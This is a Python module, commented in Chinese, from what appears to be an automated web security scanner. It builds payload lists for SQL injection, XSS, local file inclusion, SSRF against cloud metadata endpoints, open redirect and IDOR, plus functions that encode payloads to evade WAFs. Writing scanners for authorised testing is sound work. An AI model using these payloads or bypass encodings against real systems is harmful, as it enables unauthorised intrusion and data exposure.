"""Payload 阶梯与编码变形矩阵。

三层结构:
1. `LADDERS`  —— 每种漏洞类的"技术 → 候选 payload"阶梯。技术名会写进 plan 项
   的 `depth_json`, 所以**技术名是契约**, 改名要同步 DEPTH_CORE / CONDITIONAL_TECHNIQUES。
2. `variants()` —— 编码/变形矩阵: 同一条 payload 的等价写法 (WAF 绕过用), 全部归到
   `waf-bypass` 技术下, 只在 `strategy` 上区分。
3. 方言阶梯 —— `generate(..., dbms="postgresql")` 按数据库方言取用 (见 `_sql_ladder`)。

成对样本: 时延/布尔盲注的 payload 带 `role` (`control` / `probe`), 判定必须成对比较
(见 core/detection.py 的 paired_delay_signal / paired_boolean_verdict)。单次采样的
"delta >= 1000ms" 是噪声, 已废弃。
"""
from __future__ import annotations

from dataclasses import dataclass
from urllib.parse import quote

DEPTH_CORE: dict[str, list[str]] = {
    # 强制深度清单 = **任何目标上、任何方言下都能给出判定**的技术。条件性技术不在此列:
    #   - error     : 依赖数据库回显报错 —— SQLite 等没有经典报错注入的方言上无从判定,
    #                 而方言是探测过程中才知道的 (规划期无法按方言裁剪 depth_json);
    #   - waf-bypass: 只有观测到 WAF 拦截时才有意义 (无 WAF → inapplicable);
    #   - dom       : HTTP 探测判不了, 确认通道是 browser_verify_xss (浏览器执行凭据)。
    # 它们仍然会被测并写台账 (有报错就记 positive), 只是不参与"测完没测完"的判定 ——
    # 放进来会让无 WAF / 无浏览器 / 无报错回显的目标永远过不了深度门禁
    # (见 OPTIMIZATION_ROADMAP.md §3.2)。注意: 被拦截/传输失败记的是 blocked, 而
    # blocked 属"未解决"仍会卡住闭合 —— 纪律没有放松, 只是不再强求一个不存在的结论。
    "sqli": ["quote", "boolean", "time"],
    "xss": ["reflected", "filter-bypass"],
}

# 条件性技术: 会尝试、会记台账, 但不计入强制深度清单。
CONDITIONAL_TECHNIQUES: dict[str, list[str]] = {
    "sqli": ["waf-bypass", "error"],
    "xss": ["dom"],
}

# 布尔盲注: 3 组成对 (真/假条件各一条, 成对出现)。判定要求三组都成立且两侧各自稳定,
# 所以两条 payload 一组、按 control/probe 顺序排列; 2 组不够 (单组差异可能来自随机变化)。
BOOLEAN_PAIRS: list[tuple[str, str]] = [
    ("{p} AND 1=1", "{p} AND 1=2"),
    ("{p}' AND '1'='1", "{p}' AND '1'='2"),
    ("{p} AND 1=1-- -", "{p} AND 1=2-- -"),
]

# 时延盲注: 3 组成对 (SLEEP(0) 对照 vs SLEEP(delay))。对照必须存在 —— 没有对照就无法
# 区分"注入生效"与"站点整体变慢"。
TIME_DELAY_SECONDS = 5
TIME_PAIRS: list[tuple[str, str]] = [
    ("1' AND SLEEP(0)-- -", f"1' AND SLEEP({TIME_DELAY_SECONDS})-- -"),
    ("1 AND SLEEP(0)", f"1 AND SLEEP({TIME_DELAY_SECONDS})"),
    ("1' AND (SELECT SLEEP(0))-- -", f"1' AND (SELECT SLEEP({TIME_DELAY_SECONDS}))-- -"),
]

LADDERS: dict[str, list[tuple[str, list[str]]]] = {
    # 已接线 (CLASS_TO_ROLE 有对应执行器, planner 会生成计划项): sqli / xss / lfi / idor
    # 未接线 (阶梯可用但**没有执行器**, 规划期不会生成; 仅供人工/LLM 手工测试取用):
    #   ssrf / redirect —— 需要带外回调与出网授权, 见 OPTIMIZATION_ROADMAP.md §4.3
    "sqli": [
        ("quote", ["'", "1'", '"', "1'-- -"]),
        ("boolean", [item for pair in BOOLEAN_PAIRS for item in pair]),
        # waf-bypass 的候选取自 variants(编码变形矩阵)。保留 `/*!50000AND*/` 这种
        # 经典写法作为种子; 真正的绕过能力来自"同一 payload 的等价写法"矩阵。
        ("waf-bypass", [
            "1' /*!50000AND*/ 1=1",
            "1'/**/AND/**/1=1",
            "SLE/**/EP(3)",
            "%31%27%20AND%201%3D1",
        ]),
        ("error", [
            "1' AND updatexml(1,concat(0x7e,version()),1)-- -",
            "1' AND extractvalue(1,concat(0x7e,version()))-- -",
            "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
        ]),
        ("time", [item for pair in TIME_PAIRS for item in pair]),
        ("order-by", ["1 ORDER BY 10", "1 ORDER BY 20", "1 ORDER BY 30"]),
        ("limit-offset", ["1 LIMIT 1 OFFSET 0", "1 LIMIT 1;SELECT SLEEP(3)"]),
    ],
    "xss": [
        ("reflected", [
            "<script>alert(1)</script>",
            "\"><script>alert(1)</script>",
            "'><script>alert(1)</script>",
        ]),
        ("filter-bypass", [
            "<svg/onload=alert(1)>",
            "<img src=x onerror=alert(1)>",
            "\"><img src=x onerror=alert(1)>",
            '" onmouseover=alert(1) x="',
            "<ScRiPt>alert(1)</sCrIpT>",
            "<details open ontoggle=alert(1)>",
        ]),
        ("dom", ["#<img src=x onerror=alert(1)>", "#'/\"><img src=x onerror=alert(1)>"]),
    ],
    "lfi": [
        ("traversal", ["../../../etc/passwd", "....//....//....//etc/passwd",
                       "..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd"]),
        ("php-filter", ["php://filter/convert.base64-encode/resource=index.php"]),
        ("data-wrapper", ["data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg=="]),
    ],
    "ssrf": [
        ("internal-probe", ["http://127.0.0.1:80", "http://localhost:22",
                            "http://169.254.169.254/latest/meta-data/",
                            "http://100.100.100.200/latest/meta-data/"]),
        ("file-scheme", ["file:///etc/passwd", "file:///c:/windows/win.ini"]),
        ("dns-rebind-safe", ["http://127.0.0.1:6379/", "dict://127.0.0.1:6379/info"]),
    ],
    "redirect": [
        ("absolute", ["https://evil.example.com/redirected", "//evil.example.com"]),
        ("scheme-relative", ["///evil.example.com", "https:evil.example.com"]),
    ],
    "idor": [
        ("id-swap", ["{next}", "{prev}", "0", "-1", "999999"]),
    ],
}

# SQL 关键字: 大小写交替变形的对象 (WAF 常见规则只匹配大写/小写单一形态)。
SQL_KEYWORDS = ("AND", "OR", "SELECT", "UNION", "SLEEP", "BENCHMARK", "WAITFOR",
                "DELAY", "UPDATEXML", "EXTRACTVALUE", "FROM", "WHERE", "CONCAT",
                "INFORMATION_SCHEMA", "ORDER", "BY", "LIMIT", "OFFSET", "CAST", "AS")

# 全角变形: 某些 WAF 归一化不彻底, 而部分数据库/中间件会做 Unicode 折叠。
FULLWIDTH_MAP = {"'": "＇", '"': "＂", "<": "＜", ">": "＞", "(": "（", ")": "）",
                 "=": "＝", " ": "　"}

# 空白变形: 把空格换成等价的其它空白/注释分隔形式。
WHITESPACE_FORMS = ("/**/", "%09", "%0a", "%0b", "%0c", "%0d", "+", "%a0")


@dataclass
class LabeledPayload:
    technique: str
    payload: str
    # "control" / "probe": 成对统计判定的两侧; "" = 独立样本
    role: str = ""
    # 变形策略名 (case/comment/url-double/fullwidth/whitespace/hpp); 普通 payload 为 ""
    strategy: str = ""
    # 声明式阶梯里的占位符没被代入 (目前只有 {oast}): 调用方需先 oast_create 取回调地址
    unresolved: bool = False


def _alternate_case(text: str) -> str:
    """对 SQL 关键字做大小写交替 (AND → AnD), 规则匹配型 WAF 常被绕过。"""
    out = text
    for keyword in SQL_KEYWORDS:
        index = 0
        while True:
            found = out.upper().find(keyword, index)
            if found < 0:
                break
            if not _is_word_boundary(out, found, len(keyword)):
                index = found + len(keyword)
                continue
            flipped = "".join(ch.lower() if i % 2 else ch.upper()
                              for i, ch in enumerate(keyword))
            out = out[:found] + flipped + out[found + len(keyword):]
            index = found + len(flipped)
    return out


def _is_word_boundary(text: str, start: int, length: int) -> bool:
    before = text[start - 1] if start > 0 else " "
    after = text[start + length] if start + length < len(text) else " "
    return not (before.isalnum() or before == "_") and not (after.isalnum() or after == "_")


def _comment_split(text: str) -> str:
    """空格 → /**/ (SQL 注释当空白用), 并把关键字内部再切一刀。"""
    out = text.replace(" ", "/**/")
    return out


def _double_url(text: str) -> str:
    """对敏感字符先 URL 编码一次, 再整体编码一次 (双重编码穿透单层解码 WAF)。"""
    once = quote(text, safe="")
    return quote(once, safe="")


def _fullwidth(text: str) -> str:
    return "".join(FULLWIDTH_MAP.get(ch, ch) for ch in text)


def _whitespace_forms(text: str) -> list[str]:
    if " " not in text:
        return []
    return [text.replace(" ", form, 1) for form in WHITESPACE_FORMS[:4]]


def variants(payload: str, *, strategies: tuple[str, ...] | None = None) -> list[LabeledPayload]:
    """编码/变形矩阵: 同一条 payload 的等价写法。

    全部归到 `waf-bypass` 技术 (技术名是契约, 不按策略拆分), 用 `strategy` 区分;
    `strategy="hpp"` 表示"把参数名重复一次"这种**请求级**变形, 由调用方按此构造请求
    (见 agents/domain.py 的 probe_param(strategy=...))。
    """
    wanted = strategies or ("case", "comment", "url-double", "fullwidth",
                            "whitespace", "hpp")
    out: list[LabeledPayload] = []
    if "case" in wanted:
        out.append(LabeledPayload("waf-bypass", _alternate_case(payload), strategy="case"))
    if "comment" in wanted:
        out.append(LabeledPayload("waf-bypass", _comment_split(payload), strategy="comment"))
    if "url-double" in wanted:
        out.append(LabeledPayload("waf-bypass", _double_url(payload), strategy="url-double"))
    if "fullwidth" in wanted:
        out.append(LabeledPayload("waf-bypass", _fullwidth(payload), strategy="fullwidth"))
    if "whitespace" in wanted:
        out.extend(LabeledPayload("waf-bypass", form, strategy="whitespace")
                   for form in _whitespace_forms(payload))
    if "hpp" in wanted:
        # hpp 的 payload 与原文相同 (变形发生在请求层: 参数名重复一次), 因此不参与
        # "过滤掉与原文相同的变形" —— 它靠 strategy 传递语义。
        out.append(LabeledPayload("waf-bypass", payload, strategy="hpp"))
    return [item for item in out
            if item.strategy == "hpp" or item.payload != payload]


def ladder(vuln_class: str, *, dbms: str | None = None) -> list[tuple[str, list[str]]]:
    if vuln_class == "sqli":
        dialect = _sql_ladder(dbms)
        if dialect is not None:
            return _with_detections(vuln_class, dialect)
    return _with_detections(vuln_class, LADDERS.get(vuln_class, []))


def _with_detections(vuln_class: str, base: list[tuple[str, list[str]]]) -> list[tuple[str, list[str]]]:
    """把声明式检测定义 (references/detections/*.toml) **追加**到硬编码阶梯。

    只追加硬编码里没有的深度 id —— 硬编码仍是已接线类的真值来源 (sqli/xss/lfi/idor),
    声明式用来给"没有执行器的类"(ssrf/upload) 补阶梯, 也允许给已有类加新维度 (ssrf 的
    oast)。定义缺失/坏掉时回退硬编码, 不阻塞探测 (校验走 `rangers detection validate`)。
    """
    try:
        from rangers.core import detections as detections_mod
        extra = detections_mod.depths(vuln_class)
    except Exception:
        return base
    if not extra:
        return base
    have = {technique for technique, _ in base}
    return base + [(technique, payloads) for technique, payloads in extra
                   if technique not in have]


def _sql_ladder(dbms: str | None) -> list[tuple[str, list[str]]] | None:
    """按方言生成 SQLi 阶梯; 未知/未指定方言时返回 None (调用方用默认阶梯)。

    方言片段只有一处真值来源: `tools/dbfingerprint.DIALECTS`(睡眠/拼接/报错注入/注释的
    写法差异) + `time_pair()`(控制/探针成对片段)。这样"指纹 → 阶梯"不会两边各写一份。
    """
    if not dbms or dbms in ("unknown", "mysql"):
        return None
    try:
        from rangers.tools.dbfingerprint import dialect_for
    except Exception:      # 模块缺失时保守回退到默认阶梯, 不阻塞探测
        return None
    dialect = dialect_for(dbms)
    if not dialect:
        return None
    comment = dialect.get("comment") or "-- -"
    error_based = dialect.get("error_based") or ""
    version = dialect.get("version") or "1"
    layers: list[tuple[str, list[str]]] = [
        ("quote", ["'", "1'", '"', f"1'{comment}"]),
        ("boolean", [item for pair in BOOLEAN_PAIRS for item in pair]),
        ("waf-bypass", [variant.payload for variant in variants("1' AND 1=1")[:3]]
                       + ["1' /*!50000AND*/ 1=1"]),
    ]
    if error_based and "{" in error_based:
        layers.append(("error", [f"1' AND {error_based.format(expr=version)}{comment}"]))
    # 注意 time_pair 的返回顺序是 (延时片段, 零延时对照) —— 而成对样本的约定是
    # **偶数下标 = control, 奇数下标 = probe**, 所以这里必须把零延时放在前面。
    delay_fragment, zero_fragment = _dialect_time_pair(dbms)
    if delay_fragment and zero_fragment:
        layers.append(("time", [f"1' AND {zero_fragment}{comment}",
                                f"1' AND {delay_fragment}{comment}"]))
    return layers


def _dialect_time_pair(dbms: str) -> tuple[str, str]:
    """(延时片段, 零延时片段); 取不到时返回 ("","")。"""
    try:
        from rangers.tools.dbfingerprint import time_pair
    except Exception:
        return "", ""
    try:
        delay, zero = time_pair(dbms, TIME_DELAY_SECONDS)
    except Exception:
        return "", ""
    return delay or "", zero or ""


def generate(vuln_class: str, param_value: str = "1", *,
             dbms: str | None = None, oast_url: str | None = None) -> list[LabeledPayload]:
    """生成阶梯 payload。盲注技术带 control/probe 角色, 供成对统计判定使用。

    `oast_url`: 声明式阶梯里 `{oast}` 占位符的代入值 (先 oast_create 取回调地址)。
    未提供时该 payload 原样保留并标 `unresolved=True` —— 不静默丢弃, 让调用方看见
    "这里还需要一次带外回调"。
    """
    out: list[LabeledPayload] = []
    for technique, payloads in ladder(vuln_class, dbms=dbms):
        for index, payload in enumerate(payloads):
            role = ""
            if technique == "boolean":
                role = "control" if index % 2 == 0 else "probe"
            elif technique == "time":
                role = "control" if index % 2 == 0 else "probe"
            rendered = (payload.replace("{p}", param_value)
                        .replace("{next}", _bump(param_value, 1))
                        .replace("{prev}", _bump(param_value, -1))
                        .replace("{oast}", oast_url or "{oast}"))
            item = LabeledPayload(technique, rendered, role=role,
                                  unresolved="{oast}" in rendered)
            # waf-bypass 再叠加编码变形矩阵 (同一 payload 的等价写法)
            if technique == "waf-bypass":
                out.append(item)
                out.extend(LabeledPayload("waf-bypass", variant.payload, strategy=variant.strategy)
                           for variant in variants(rendered))
            else:
                out.append(item)
    return out


def _bump(value: str, delta: int) -> str:
    try:
        return str(max(0, int(value) + delta))
    except ValueError:
        return value


def depth_core(vuln_class: str) -> set[str]:
    return set(DEPTH_CORE.get(vuln_class, []))


def mandatory_techniques(vuln_class: str) -> list[str]:
    """写进 plan 项 depth_json 的技术清单 = **判定时必须全部给出结论**的那些。

    有 DEPTH_CORE 的类用它 (条件性技术排除在外); 没有的类用整条阶梯 (它们的技术都
    必然产出 positive/negative)。绝不要把条件性技术写进 depth_json —— completion 会
    要求清单里每一项都有 positive/negative, 而 waf-bypass 在无 WAF 的目标上只能是
    inapplicable, 那会让整个 plan 项永远无法闭合 (见 OPTIMIZATION_ROADMAP.md §3.2)。

    只读**硬编码** LADDERS, 不读声明式检测定义 (references/detections/*.toml):
    声明式的 ssrf/upload 阶梯含需要出网/带外回调的深度 (oast), 一旦写进 depth_json
    就会造出无执行器可闭合的永久缺口。声明式深度只用于 payload 生成与判定提示。
    """
    core = DEPTH_CORE.get(vuln_class)
    if core:
        return list(core)
    return [technique for technique, _ in LADDERS.get(vuln_class, [])]
